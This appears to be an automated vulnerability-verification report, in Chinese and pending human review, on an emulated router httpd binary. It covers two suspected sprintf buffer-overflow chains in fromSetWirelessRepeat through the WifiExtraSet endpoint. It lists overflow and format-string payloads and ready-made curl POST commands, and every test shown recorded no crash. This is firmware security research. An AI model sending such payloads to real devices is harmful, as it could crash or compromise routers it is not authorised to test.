# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261228e/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 2 · `fromSetWirelessRepeat` → sprintf[bof]

- 结论：**未打出崩溃**
- 源：websGetVar(wl_mode) · via `v7` · 端点 `WifiExtraSet`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `wl_mode` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `wl_mode` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `wl_mode` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `wl_mode` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `wl_mode` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |
| `wl_mode` = `%s%s%s%s%s%s%s…（64B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/WifiExtraSet" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "wl_mode=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

## 链 3 · `fromSetWirelessRepeat` → sprintf[bof]

- 结论：**未打出崩溃**
- 源：websGetVar(wifi_chkHz) · via `Var` · 端点 `WifiExtraSet`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `wifi_chkHz` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `wifi_chkHz` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `wifi_chkHz` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `wifi_chkHz` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `wifi_chkHz` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/WifiExtraSet" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "wifi_chkHz=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

